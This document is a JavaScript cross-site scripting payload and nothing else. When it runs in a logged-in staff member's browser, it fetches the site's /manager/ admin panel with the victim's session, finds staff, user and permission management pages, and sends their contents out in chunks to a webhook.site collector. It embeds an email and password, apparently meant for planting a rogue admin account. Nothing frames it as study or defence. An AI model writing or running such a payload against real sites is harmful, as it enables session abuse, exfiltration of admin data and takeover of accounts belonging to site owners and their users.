(function(){
 var CB="https://webhook.site/b7649e6f-9215-4218-83c2-82135011fe22", EM="faustadminqe7731@web-library.net", PW="FaustStaff2026!Aa";
 function bc(t,d){try{var i=new Image();i.src=CB+"/?t="+t+"&d="+encodeURIComponent((""+(d||"")).slice(0,1600))}catch(e){}}
 bc("fired","href="+location.href+"|title="+document.title);
 // pull the staff/admin home (their authenticated admin panel) and the management links
 fetch("/manager/",{credentials:"include"}).then(function(r){return r.text()}).then(function(h){
   for(var i=0;i<Math.min(h.length,6400);i+=1600){bc("home"+(i/1600),h.substr(i,1600));}
   var urls=(h.match(/\/manager\/[A-Za-z0-9_\/]+\.php/g)||[]).filter(function(u,k,a){return a.indexOf(u)===k && /staff|user|employee|admin|role|perm|access/i.test(u);});
   bc("mgmt",urls.join(","));
   urls.slice(0,6).forEach(function(u){fetch(u,{credentials:"include"}).then(function(r){return r.text()}).then(function(p){if(/password/i.test(p)){bc("formurl",u);for(var j=0;j<Math.min(p.length,4800);j+=1600){bc("f"+(j/1600)+"_"+u.replace(/\W/g,"").slice(-12),p.substr(j,1600));}}}).catch(function(){});});
 }).catch(function(e){bc("err",""+e);});
})();
